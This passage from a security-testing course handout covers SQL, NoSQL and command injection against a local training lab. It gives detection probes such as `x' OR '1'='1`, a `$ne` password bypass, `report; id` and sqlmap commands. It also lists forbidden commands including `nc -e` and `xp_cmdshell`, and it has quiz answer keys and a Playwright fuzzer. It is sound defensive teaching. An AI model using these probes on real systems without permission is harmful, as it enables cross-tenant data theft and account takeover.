```text
You are a QA engineer specialised in application security (OWASP A03:2021 / A05:2025 Injection).
Here is a function from a TEST API (no secrets):
<paste the function / route here, for example the GET /api/v1/transactions handler>
Task:
1. Build a table: parameter, source (query/body/header), sink (SQL WHERE, ORDER BY, LIMIT,
   NoSQL filter, command line, template), context (string, number, identifier, object, argument).
2. For each row, propose 2–3 non-destructive DETECTION probes (no DROP, DELETE, UPDATE,
   no reading of system files, no reverse shell) and the expected signal if it is vulnerable.
3. Propose the correct fix for each context (parameterisation, allowlist, schema, no shell).
4. Write a table-driven Playwright test with an oracle: status < 500, no database messages,
   no data from another tenant.
5. Mark with [TO VERIFY] any claim about the syntax of a specific engine or shell.
```

**Guardrails – what you do NOT take on trust:**

- **Destructive payloads "as an example":** if the answer contains `DROP`, `DELETE`, `UPDATE`, `xp_cmdshell`, `rm`, `nc -e` or password extraction, remove them. Do not run them even against the lab: they have no detection value.
- **"Escape the quote and it's fixed":** escaping is not a fix (Chapter 4). Ask explicitly for parameterised queries and allowlists.
- **Engine-specific syntax** (`SLEEP()` in MySQL, `pg_sleep()` in PostgreSQL, `WAITFOR DELAY` in SQL Server, `randomblob()` in SQLite): check the engine's documentation; AI often mixes them up.
- **The test oracle:** a generated test that only checks `status !== 500` misses cross-tenant leaks. Always check the body too.
- **Proprietary code and real data:** send only the code allowed by the team's policy, without secrets, without customer data.
:::

### 8.4 Recap sheet

| Topic | Remember | Tool / check |
|---|---|---|
| Mechanism | Data pasted into an interpreter's text becomes code; look for sources and sinks | code review, API documentation |
| SQL – string | `'` → error, `''` → normal; `AND '1'='1` / `'1'='2` → contrast | `curl`, Fig. 8 |
| SQL – identifier / number | `ORDER BY (CASE WHEN …)`, `limit=abc`; no quote needed | `curl` |
| SQL – fix | bound `?` parameters; allowlist for columns and direction; type validation; generic errors | the PR diff, `injection.spec.ts` |
| NoSQL | the client's object becomes the filter: `{"$ne":null}`, `$regex`, foreign fields | `curl` with JSON, `?x[$ne]=` |
| NoSQL – fix | type schema (string, length, format), filter built on the server, tenant on the server | `zod` / JSON Schema |
| Command injection | `;`, `&&`, `\|`, `$( )`, `` ` ``, `#`; in-band, error, time, OOB detection \| `curl -w "%{time_total}"` \|
| Command injection – fix | no shell (`execFile` with a list), `--`, allowlist, server-generated name | code review |
| Other injections | SSTI `{{7*7}}`, LDAP `*`, CRLF `%0d%0a`, CSV `=1+1` | `curl`, opening the export |
| Tools | sqlmap `--technique=B --level=1 --risk=1`, ZAP Active Scan only on the lab; manual confirmation | sqlmap, ZAP, Burp Intruder |
| OWASP | A03:2021 → **A05:2025** Injection; CWE-89, CWE-943, CWE-78, CWE-88 | dual classification in reports |

## Hands-On In-Browser FinPulse Labs 🛡️

::: tip ⚡ Instant Practice (No Docker Required)
Test query parameterization and tenant row isolation on `/api/v1/transactions` directly in your browser across **Vulnerable (`:3000`)** and **Secure (`:3001`)** modes.
:::

<SecurityLab id="sec-lab-s5-sqli-error" />

<SecurityLab id="sec-lab-s5-sqli-isolation" />

## Chapter 9: Interactive Challenges and the Practical Mission 🎮

::: info 🧠 Perspective
The **15 challenges** below are the ones on the Session 5 page of the QualiAdept LMS (the `<InteractiveChallenge>` component), in progressive order: Easy → Medium → Advanced. Each one shows its LMS ID, type, tag and the handout chapter it refers to. You choose the answer, press **Check** and get the explanation right away. Your progress is saved by the challenge **ID**. Try each challenge before reading the solution in the Appendix: most of them have a plausible distractor, built from the mistakes testers make most often when they start.
:::

> 💡 Did you know? The LMS component shows the explanation and the correct option even after a wrong answer. Read the explanation to the end; don't stop at the green colour: the "Solved" badge shows you ticked the challenge, not that you understood it.

### 9.1 Spot the SQL Injection in a Ledger Filter API

<InteractiveChallenge id="sec-s5-1" />

### 9.2 The First Character You Send

<InteractiveChallenge id="sec-s5-8" />

### 9.3 What Replaces the Concatenated Value?

<InteractiveChallenge id="sec-s5-11" />

### 9.4 Code Review: the Export Command Injection

<InteractiveChallenge id="sec-s5-7" />

### 9.5 The QualiAdept Detection Method, in Order

<InteractiveChallenge id="sec-s5-9" />

### 9.6 Which Request PROVES SQL Injection?

<InteractiveChallenge id="sec-s5-4" />

### 9.7 Securing Dynamic Sort Parameters (`?sort=amount`)

<InteractiveChallenge id="sec-s5-3" />

### 9.8 Which Are Real Fixes for `/transactions`?

<InteractiveChallenge id="sec-s5-5" />

### 9.9 Testing NoSQL Injection Against a MongoDB API

<InteractiveChallenge id="sec-s5-2" />

### 9.10 The Fix for the `$regex` Operator in Search

<InteractiveChallenge id="sec-s5-6" />

### 9.11 sqlmap "with a Hand on the Brake"

<InteractiveChallenge id="sec-s5-15" />

### 9.12 The WSTG Id for Rows INJ-10…INJ-12

<InteractiveChallenge id="sec-s5-12" />

### 9.13 Which Parameters Can NOT Be Bound with a Placeholder?

<InteractiveChallenge id="sec-s5-10" />

### 9.14 Which Are NoSQL Operator-Injection Probes?

<InteractiveChallenge id="sec-s5-14" />

### 9.15 The Time-Based Proof Without Coincidences

<InteractiveChallenge id="sec-s5-13" />

### 9.16 The practical mission: "The detection fuzzer" for the FinPulse data routes

The FinPulse team has fixed the three findings and asks you for a safety net: a test that catches **any** injection regression on the data routes, not just the payloads from the reports. You work on the lab, in both modes.

**Deliverables:**

1. **The map of sources and sinks** for `GET /api/v1/transactions`, `POST /api/v1/customers/search` and `POST /api/v1/exports`: parameter, sink, context, chosen probes (start from the list in the Chapter 1 reflection exercise).
2. **A new Playwright file**, `security-tests/tests/s5/mission-injection-fuzz.spec.ts`, with:
   - a table-driven test for **every** parameter of `/transactions` and at least eight probes, with the oracle from Fig. 14;
   - a test for `/customers/search` with at least six bodies of wrong types (operators, array, number, foreign field, root-level operator);
   - a **timing** test for `/exports` (`sleep 2`) and an argument injection test on `format`.
3. **The run** in both projects: every test passes in `secure` and shows as "expected to fail" in `vulnerable`; attach the run summary.
4. **A vulnerability report** in the QualiAdept format for a finding that the existing suite did **not** cover (for example, `page` with a non-integer value in vulnerable mode, or `stack` in the `500` response from `/customers/search`).
5. **Bonus:** extend the fuzzer with a timing check for `/transactions` (no probe may take more than three times as long as the baseline) and explain in two sentences why such a test can be flaky in CI and how you would stabilise it.

**Acceptance criteria of the mission:**

- no probe is destructive (no `DROP`, `DELETE`, `UPDATE`, `INSERT`, no reading of system files outside the simulated shell);
- the oracle checks **status, body and tenant**, not just the status code;
- every test with `knownVulnerability` fails in `vulnerable` and passes in `secure` (if a test passes in both, the oracle is too weak);
- the report has the OWASP 2021 **and** 2025 classification, CWE, WSTG, a CVSS 4.0 vector and a concrete recommendation;
- no request was sent outside the local lab.

## Bonus Chapter: Three Real Injection Incidents 📰

### B.1 TalkTalk (2015): legacy web pages and an SQL Injection known for years

In October 2015 the British telecoms operator TalkTalk announced an attack on its website. The investigation by the UK data protection authority (ICO) established that the attackers had used **SQL Injection** against three old web pages, inherited with the acquisition of Tiscali's UK operations, pages the company did not know were still reachable and which used a vulnerable version of database software. The personal data of **156,959** customers was accessed, including **15,656** bank account numbers with their sort codes.

The ICO highlighted three things that are, in fact, QA findings: the vulnerability was **publicly known** and a fix had been available for years; the company had suffered **two earlier attacks** that same summer without investigating seriously; and the pages appeared in no inventory. In October 2016 the ICO imposed a fine of **£400,000**, the largest in its history at the time. Among the people convicted for the attack were teenagers, which says a lot about the technical difficulty: automated tools against an unmaintained target.

![Photo 6 — TalkTalk's building ("The White Building") in London](/images/sessions/security-testing-owasp/photos/sec_s5_talktalk.jpg)
<span class="image-caption">**Photo 6** — TalkTalk's building in London. The 2015 incident did not start in the main application but in forgotten pages inherited through an acquisition. Source: Simon Richards, Wikimedia Commons, licence CC BY-SA 3.0 (https://commons.wikimedia.org/wiki/File:TalkTalk_The_White_Building_(National_Wear_Red_Day_2012).JPG).</span>

**The lesson for QA:** the attack surface also includes what nobody tests any more. The route inventory from Session 1 and the injection matrix from this session must be applied to "legacy" pages too, not only to new features.

### B.2 MOVEit Transfer (2023): one SQL Injection, more than 2,700 organisations

MOVEit Transfer, Progress Software's managed file transfer product, is used by banks, hospitals, universities and public institutions. At the end of May 2023 the **Cl0p** ransomware group exploited a previously unknown vulnerability, **CVE-2023-34362**: an **SQL Injection** in the web application, reachable without authentication. Through it, the attackers installed a web shell (named **LEMURLOOT** by researchers, in the form of the file `human2.aspx`) and downloaded the files stored on the servers. Progress published the fix on 31 May 2023, and CISA and the FBI issued the joint advisory **AA23-158A**. In the following weeks two more SQL Injections were found in the same product (CVE-2023-35036 and CVE-2023-35708).

The scale made MOVEit one of the largest incidents of the decade: according to public tallies (for example the one kept by Emsisoft), more than **2,700 organisations** and around **90 million people** were affected, most of them indirectly, through suppliers that used the product. Cl0p encrypted nothing: it blackmailed the victims with the publication of the data.

**The lesson for QA:** a single SQL Injection in a product used by many becomes a **supply chain** incident (A06:2021 / A03:2025). For third-party products the tester cannot audit the code, but can check the version inventory, the time taken to apply patches and whether the administration interface is publicly exposed. And for in-house products the lesson is simple: the parameterised query is not an optimisation but the minimum condition.

### B.3 Rocket.Chat (2021): NoSQL Injection, from `$regex` to an administrator account takeover

In 2021, SonarSource researchers analysed **Rocket.Chat**, an open-source chat platform used by many organisations as an alternative to Slack, built on Node.js and MongoDB. They found an unauthenticated **blind NoSQL Injection** in the method that returned the password policy for a reset token (**CVE-2021-22911**): the `token` parameter was placed directly into the MongoDB query. By sending an object `{"$regex": "^a"}` instead of a string and observing the difference between responses, an attacker could rebuild, character by character, the **password reset token** of any user who had requested a reset, and take over their account. A second injection, with `$where`, in a route reachable by authenticated users, allowed administrators' data to be extracted and, from there, through the integrations feature, code to be executed on the server. The problems were fixed in versions 3.11.4, 3.12.4 and 3.13.2.

![Photo 7 — The Rocket.Chat interface](/images/sessions/security-testing-owasp/photos/sec_s5_rocketchat.jpg)
<span class="image-caption">**Photo 7** — The Rocket.Chat interface. The 2021 vulnerability was exactly the pattern from Chapter 5: a parameter that should have been a string was accepted as an object. Source: Gabriel Engel, Wikimedia Commons, licence CC BY-SA 4.0 (https://commons.wikimedia.org/wiki/File:Rocket.Chat_Screenshot.png).</span>

**The lesson for QA:** the `$regex` probe in your lab is the same as the one in the real incident. The difference between "two different responses" and "taking over the administrator account" is only patience. That is why, in the report, the boolean contrast is enough for High severity: the impact is demonstrated by the mechanism, not by the number of characters extracted.

::: info 🧪 Reflection exercise
Pick one of the three incidents and write the test (manual or Playwright) that would have caught it **before** production: the route, the parameter, the probe, the oracle. Then answer the harder question: in your team's process, **who** would have run that test and **when**? If the answer is "nobody, because the page was old" or "nobody, because the product is bought in", you have found a process gap, not just a technical one.
:::

## Appendix: Solutions and Hints

### Solutions to the interactive challenges (Chapter 9)

#### Challenge 9.1 – Spot the SQL Injection in a Ledger Filter API (`sec-s5-1`)

**Correct answer:** Line 3: `` const query = `SELECT id, amount FROM ledger WHERE tenant_id = ${tenantId} AND status = '${statusFilter}'`; ``

**Explanation:** Line 3 interpolates `${statusFilter}` (user-controlled via `?status=`) straight into SQL. The payload `x' OR '1'='1` changes the logic and returns every tenant's rows (A03:2021, CWE-89, WSTG-INPV-05). `${tenantId}` is interpolated as well. It comes from the verified token, but the style is still wrong. Fix the whole query: `pool.query("SELECT id, amount FROM ledger WHERE tenant_id = $1 AND status = $2", [tenantId, statusFilter])`. Lines 1, 2 and 4 don't build SQL.

#### Challenge 9.2 – The First Character You Send (`sec-s5-8`)

**Accepted answers:** `'`, `%27`, `completed'`

**Explanation:** `'` (the single quote, `%27` URL-encoded) – it closes the literal, and in vulnerable mode SQLite answers `500` with `SQLITE_ERROR: unrecognized token: …` (plus a `sql` field with the whole query, which is a second defect). In secure mode the answer is `400 Invalid status`. The next step is the contrast (step 4): `''` (the doubled quote becomes a literal character, so `200`, no error) versus `'`. The difference shows the input is treated as code. `"` doesn't close a single-quoted literal, and `--` and `;` only help once the literal is closed. A quote is not an attack, it is a question.

#### Challenge 9.3 – What Replaces the Concatenated Value? (`sec-s5-11`)

**Accepted answers:** `?`, `status = ?`, `status=?`, `AND status = ?`, `and status=?`

**Explanation:** `?` – the correct fragment is `AND status = ?`, and the value is bound separately (`params.push(status)`). The engine compiles the structure first and then uses the value only as data. The payload `x' OR '1'='1` literally looks for a status with that text and finds nothing. Common mistake: `'?'` in quotes becomes a literal question mark, not a placeholder. `${status}` is still concatenation (a template string), and `%s` is other drivers' syntax (Python). PostgreSQL uses `$1`, but the engine here is SQLite.

#### Challenge 9.4 – Code Review: the Export Command Injection (`sec-s5-7`)

**Correct answer:** Line 3: `` const cmd = `convert --format ${format} --out /exports/${filename}.${format}`; ``

**Explanation:** Line 3: `filename` goes unvalidated into a shell-interpreted string, so `filename` = `report; id` or `report && whoami` appends commands (CWE-78, WSTG-INPV-12). In the lab the simulated shell answers with fake output, e.g. `uid=1000(finpulse) gid=1000(finpulse) groups=1000(finpulse)`. Line 5 makes it worse by returning the command and its output to the client. Line 2 is fine: `format` is restricted to an allowlist. Line 4 only runs what line 3 built (the problem is the construction). FinPulse SECURE fix: no shell at all. The export is done in code and `filename` must match `^[A-Za-z0-9_-]{1,40}$` (otherwise `400` "Invalid filename") (if an external program is unavoidable: `execFile` with separate arguments, never a string).

#### Challenge 9.5 – The QualiAdept Detection Method, in Order (`sec-s5-9`)

**Correct answer:**

1. Baseline: the legitimate request (`status=completed`), with status, result count and order saved
2. Syntax probe: a character with a special meaning for that context (`'` on `status`, `abc` on `limit`)
3. Contrast: two variants that would give the same result if the input were data (`''` versus `'`, `AND '1'='1` versus `AND '1'='2`)
4. Minimal proof of impact: a row a correct query could never return (a `t-beta` transaction), and then you STOP
5. Report: the exact request, the response, the impact, the CVSS 4.0 vector and the proposed fix
6. Retest on the fixed version + the automated regression test in the suite

**Explanation:** The order from 2.4: baseline → syntax → contrast → minimal proof → report → retest + regression. Every step produces saved evidence. A report that jumps from step 3 to "it could delete the database" won't be taken seriously. One that shows step 5 (a `t-beta` row received with Alice's token) cannot be disputed. "You stop" is part of the method: no extra data extraction, no `--dump`. The retest uses EXACTLY the same sequence against the fixed version.

#### Challenge 9.6 – Which Request PROVES SQL Injection? (`sec-s5-4`)

**Correct answer:** Line 4: `?status=x' OR '1'='1            → 200 OK · "total": 30, including 9021–9030 (t-beta)`

**Explanation:** Line 4: `OR '1'='1'` is always true and, because of precedence (`AND` before `OR`), it also cancels the tenant filter. Result: all 30 seed transactions, including Org Beta's 9021–9030. That is the proof: cross-tenant confidentiality impact (A03 + A01). Line 2 (an error on a single quote) is a strong hint, not proof. Line 3 (a doubled quote gives 0 rows) confirms the quote is interpreted by SQL. Lines 1 and 5 are baselines. All are non-destructive detection payloads: no `DROP`, no `UPDATE`. In SECURE `status` is validated as an enum (`completed`/`pending`/`failed`), so any other value gets `400` "Invalid status".

#### Challenge 9.7 – Securing Dynamic Sort Parameters (`?sort=amount`) (`sec-s5-3`)

**Correct answer:** D) By a server-side allowlist map that rejects any unknown value.

**Explanation:** D – correct: placeholders bind values, not identifiers, so the column name and direction come from a fixed server-side map (`ALLOWED_SORTS[req.query.sort]`, `order` only `ASC`/`DESC`), and anything else gets `400` or the default sort. A – wrong: `trim()` doesn't remove `, (SELECT …)` or other expressions. B – wrong: a cookie is still client-controlled input. C – wrong: the UI dropdown is bypassed with curl (trust boundary, S1).

#### Challenge 9.8 – Which Are Real Fixes for `/transactions`? (`sec-s5-5`)

**Correct answer:** A + B + C

**Explanation:** A – correct: bound parameters cannot change the SQL structure. B – correct: identifiers (column, direction) can't be parameterised, so they come from an allowlist. C – correct: type validation closes injection in numeric contexts (`LIMIT 5 OFFSET 0; …`) and prevents resource abuse (`limit=1000000`). D – wrong: a character blocklist can be bypassed (numeric contexts without quotes, `ORDER BY`) and breaks legitimate data (`O'Brien`). E – wrong: a text-based WAF is trivially bypassed (`OR 2>1`, comments, encoding). It can be an extra layer of defence, not a fix.

#### Challenge 9.9 – Testing NoSQL Injection Against a MongoDB API (`sec-s5-2`)

**Correct answer:** B) `{"email": "admin@alpha.finpulse.test", "password": {"$ne": null}}` – an object instead of a string.

**Explanation:** B – correct: if the server doesn't check that `password` is a string, the object `{"$ne": null}` becomes a MongoDB operator ("any password not equal to null") and login succeeds without a password (CWE-943, WSTG-INPV-05.6). The same kind of issue appeared in Rocket.Chat, CVE-2021-22911. Fix: strict type validation (`typeof password === 'string'` / zod), plus passwords stored as hashes and compared with `bcrypt.compare`, not in the query. A – a functional test, not injection. C – SQL syntax, which MongoDB doesn't interpret. D – worth testing (missing field → `400`) but not operator injection.

#### Challenge 9.10 – The Fix for the `$regex` Operator in Search (`sec-s5-6`)

**Correct answer:** A) Server-side type validation: `email` must be a string, and any object gets `400`.

**Explanation:** A – correct: if `email` can only be a string, an object `{"$regex": …}` (or `$ne`, `$gt`) never reaches the query (CWE-943). In FinPulse SECURE the same request gets `400` "email must be a string", and the tenant filter is enforced server-side. Alternatively, apply an operator sanitizer recursively. B – wrong: `$regex` sits at the second level (`email.$regex`), so a top-level-only filter misses it. C – wrong: it reduces the data per request, but the attacker paginates. D – wrong: it slows the attack down, but the injected operator still works.

#### Challenge 9.11 – sqlmap "with a Hand on the Brake" (`sec-s5-15`)

**Correct answer:** C) `sqlmap -u "http://localhost:3000/api/v1/transactions?status=completed" -H "Authorization: Bearer $TOKEN" -p status --technique=B --level=1 --risk=1 --batch --flush-session`

**Explanation:** C – correct: `-p status` (only the suspected parameter), `--technique=B` (boolean-blind, the same technique as the manual test), `--level=1 --risk=1` (fewest payloads, no `OR` on dangerous statements), `--flush-session` (a real retest), local lab only. Expected result in vulnerable mode: `parameter 'status' appears to be 'AND boolean-based blind' injectable`. A – wrong: `--dump-all` extracts data, and the minimal proof is a single row. B – wrong: `--risk=3` can modify data (`OR` in an `UPDATE`) and you have no consent. D – wrong: `--os-shell` is exploitation, not detection, and it is on the forbidden list. E – wrong: production is outside the rules of engagement, and a WAF doesn't fix the code. sqlmap confirms, but your report stays the manual one.

#### Challenge 9.12 – The WSTG Id for Rows INJ-10…INJ-12 (`sec-s5-12`)

**Accepted answers:** `WSTG-INPV-12`, `INPV-12`, `WSTG INPV 12`, `WSTG-INPV-012`

**Explanation:** WSTG-INPV-12 – Testing for Command Injection. The rest of the matrix: `WSTG-INPV-05` = SQL Injection (INJ-01…05), `WSTG-INPV-05.6` = NoSQL Injection (INJ-07, 08), `WSTG-ERRH-01` = error messages (INJ-06, 13), `WSTG-ATHZ-02` = the tenant filter (INJ-03, 09). The full classification of the export finding: `A03:2021 / A05:2025 Injection · CWE-78 · WSTG-INPV-12`. Expected result in secure mode: `400 Invalid filename`, in less than one second.

#### Challenge 9.13 – Which Parameters Can NOT Be Bound with a Placeholder? (`sec-s5-10`)

**Correct answer:** C + D

**Explanation:** C and D – correct: `sort` is an identifier and `order` is a keyword. Placeholders can't bind them, so the value in the SQL must come from a server-side mapping (`SORT_COLUMNS[req.query.sort]` → `createdAt`, `amount`…, with the direction chosen by the server: `'ASC'`/`'DESC'`). Otherwise the answer is `400 Invalid sort column` / `Invalid sort order`. A – wrong: `search` is bound (`description LIKE ?` with the value `%…%`, where the percent signs are part of the value). B – wrong: `status = ?` plus the `completed|pending|failed` enum. E – wrong: in the secure code `LIMIT ? OFFSET ?` are bound as numbers after the `limit must be an integer 1-100` check. Takeaway: "I tested SQLi with a quote in the search box" does not cover the contexts without quotes.

#### Challenge 9.14 – Which Are NoSQL Operator-Injection Probes? (`sec-s5-14`)

**Correct answer:** B + C + E

**Explanation:** B – correct: a comparison operator. If the result count grows (vulnerable: all 8 customers, both tenants), the operator was interpreted. C – correct: the boolean contrast, where two different responses mean control over the logic. E – correct: a root-level operator. Vulnerable mode returns everything, secure answers `400`. A – wrong: this is the baseline, a legitimate value (and an isolation test: in secure, Alice gets zero results for a Beta customer, INJ-09). D – wrong: an SQL payload inside a string. To a document engine it's just text, so it doesn't test operators. In secure mode the answer to B, C and E is `400 {"error":"bad_request","message":"email must be a string"}`.

#### Challenge 9.15 – The Time-Based Proof Without Coincidences (`sec-s5-13`)

**Correct answer:**

1. Baseline: the legitimate export (`"filename":"report"`) 3 times, noting the time (`curl -w '%{time_total}'`)
2. `"filename":"report; sleep 0 #"` 3 times – the time must stay at the baseline
3. `"filename":"report; sleep 1 #"` and `"report; sleep 2 #"`, 3 repetitions each
4. Check the linear relation: the delay grows in proportion to N (~0 s, ~1 s, ~2 s), so it is not a network coincidence
5. Control: the same payload against secure mode → `400 Invalid filename` in under a second, then the report with the timing table

**Explanation:** The QualiAdept rule from 6.3: three repetitions, three values, a linear relation, plus a control request against secure mode. The baseline gives the normal time, `sleep 0` shows the separator itself slows nothing, `sleep 1`/`sleep 2` give the proportionality. Keep the values small: in the lab `sleep` is capped at 2 s, and on a real system you don't want to tie up threads. The channel you choose does not change the vulnerability, only the proof. Out-of-band (DNS) is used only with explicit consent.

### The reflection exercises – hints

**Chapter 1 (invisible inputs):** good answers include at least one sort parameter (sink `ORDER BY`), a header (for example `X-Forwarded-For` stored in a log or an audit table, so a possible second-order injection), a file name (sink file system or command line), a value stored and read back (second-order injection) and a nested JSON field (NoSQL filter). The preferred confirmation method is asking the developer or a code review; error messages are an indirect confirmation.

**Bonus Chapter (the incidents):** for TalkTalk, the test is the INJ-01…INJ-03 matrix applied to the pages in the complete route inventory, run at every release (including inherited pages); the process responsibility: the route inventory and the decommissioning of old pages. For MOVEit, the test for a third-party product is checking the version and the patch time (Session 7), plus the INJ-01/INJ-02 probes on an isolated environment, with the vendor's consent. For Rocket.Chat, the test is INJ-07 applied to the `token` parameter: `{"$regex":"^a"}` must receive `400`, not a response different from the one for a non-existent token.

### The practical mission – reference solution for the fuzzer

The instructor's reference solution, verified in both modes in GitHub Actions: all 9 tests pass in `secure` (the `security-gates` run https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329083, 239/239 for the whole suite) and all 9 show as expected failures in `vulnerable` (the `vulnerable-demo` run https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329363, 0 unexpected results). Below is the English copy from the English source ZIP (test names and comments translated, identical logic):

```typescript
import { test, expect, USERS, knownVulnerability } from '../../lib/fixtures';

// QualiAdept · Security Testing (OWASP) · Session 5 – reference solution of the practical mission (English copy: names and comments translated, same logic)
// Table-driven DETECTION fuzzing on every parameter of /transactions, on /customers/search and on /exports.
// The rules (the oracle) describe the SECURE behaviour: no 5xx, no database message, no row from another tenant,
// no NoSQL operator accepted, no input-controlled delay. ⚖️ Only against the local FinPulse lab.

const SQL_PROBES = ["'", "''", '"', "x' OR '1'='1", '1 AND 1=1', '(SELECT 1)', '-1', 'abc', '%', '\\'];
const PARAMS = ['search', 'status', 'sort', 'order', 'page', 'limit'] as const;
const DB_ERROR = /SQLITE|SQL syntax|ORA-\d+|PG::|psql|unrecognized token|no such column/i;

test.describe('S5 · mission: detection fuzzing for injections', () => {
  test.beforeEach(async ({ lab }) => lab.reset());

  for (const param of PARAMS) {
    test(`/transactions?${param}=… produces no 5xx, SQL errors or cross-tenant data`, async ({ lab, request, labMode }) => {
      knownVulnerability(labMode, `A03 SQL injection via ${param}`);
      const headers = await lab.as(USERS.alice);
      for (const probe of SQL_PROBES) {
        const r = await request.get('/api/v1/transactions', { headers, params: { [param]: probe } });
        const text = await r.text();
        expect(r.status(), `${param}=${probe}`).toBeLessThan(500);
        expect(text, `${param}=${probe}`).not.toMatch(DB_ERROR);
        if (r.status() === 200) {
          for (const t of JSON.parse(text).items) expect(t.tenantId, `${param}=${probe}`).toBe('t-alpha');
        }
      }
    });
  }

  test('/customers/search rejects any non-string value (operators, lists, numbers, foreign fields)', async ({ lab, request, labMode }) => {
    knownVulnerability(labMode, 'A03 NoSQL operator injection');
    const headers = await lab.as(USERS.alice);
    const bodies: unknown[] = [
      { email: { $ne: null } }, { email: { $gt: '' } }, { email: { $regex: '.*' } }, { email: { $in: ['billing@fabrikam.example'] } },
      { email: ['billing@contoso.example'] }, { email: 123 }, { tier: 'gold' }, { $or: [{}] },
    ];
    for (const data of bodies) {
      const r = await request.post('/api/v1/customers/search', { headers, data });
      expect(r.status(), JSON.stringify(data)).toBe(400);
      expect(await r.json()).toEqual({ error: 'bad_request', message: 'email must be a string' });
    }
  });

  test('/exports: an injected delay (sleep) has no effect and the file name is validated', async ({ lab, request, labMode }) => {
    knownVulnerability(labMode, 'A03 OS command injection (time-based detection)');
    const headers = await lab.as(USERS.alice);
    const t0 = Date.now();
    const r = await request.post('/api/v1/exports', { headers, data: { format: 'csv', filename: 'report; sleep 2 #' } });
    const ms = Date.now() - t0;
    expect(r.status()).toBe(400);
    expect(ms, 'the response must not wait for the injected command').toBeLessThan(1500);
  });

  test('/exports: the format is validated (argument injection via --format)', async ({ lab, request, labMode }) => {
    knownVulnerability(labMode, 'A03 argument injection in format');
    const headers = await lab.as(USERS.alice);
    const r = await request.post('/api/v1/exports', { headers, data: { format: 'csv --out /exports/../x', filename: 'report' } });
    expect(r.status()).toBe(400);
    expect(await r.json()).toEqual({ error: 'bad_request', message: 'Invalid format' });
  });
});
```

Points to discuss when marking:

- **The `page` parameter:** in vulnerable mode a non-integer value reaches `OFFSET` (see 3.5). A fuzzer that tests only `search` and `status` misses this path; that is why the parameter list is complete.
- **The tenant oracle** applies only to `200` responses: a `400` has no `items`.
- **The timing test** uses a wide threshold (1.5 s for a `sleep 2`) so as not to be flaky in CI; a more robust variant compares with the average of three baseline requests.
- **Argument injection on `format`:** in secure mode the allowlist rejects any value outside the list; the test proves the fix did not cover only `filename`.

### The session's scripts

| Script (`examples/s5/`) | What it demonstrates | Chapter |
|---|---|---|
| `s5_01_baseline.sh` | the baseline of the transactions route (filter, sorting, pagination) | 3.1 |
| `s5_02_sqli_errors.sh` | the quote, the doubled quote, the error and the query in the response | 3.2 |
| `s5_03_sqli_boolean.sh` | the boolean contrast and `OR '1'='1` across tenants | 3.3 |
| `s5_04_sqli_orderby_limit.sh` | `ORDER BY` with `CASE WHEN`, `LIMIT` and `OFFSET` | 3.5 |
| `s5_05_nosql.sh` | the `$ne`, `$regex` operators, the foreign field, `$where` | 5.2–5.3 |
| `s5_06_cmdi.sh` | `;`, `$( )`, `\|`, `&&`, `sleep` on the simulated shell | 6.2–6.4 |

Each script is run with `bash examples/s5/<script>.sh` against vulnerable mode and with `BASE=http://localhost:3001 bash examples/s5/<script>.sh` against secure mode; the scripts reset the lab at the start, so they can be run in any order.
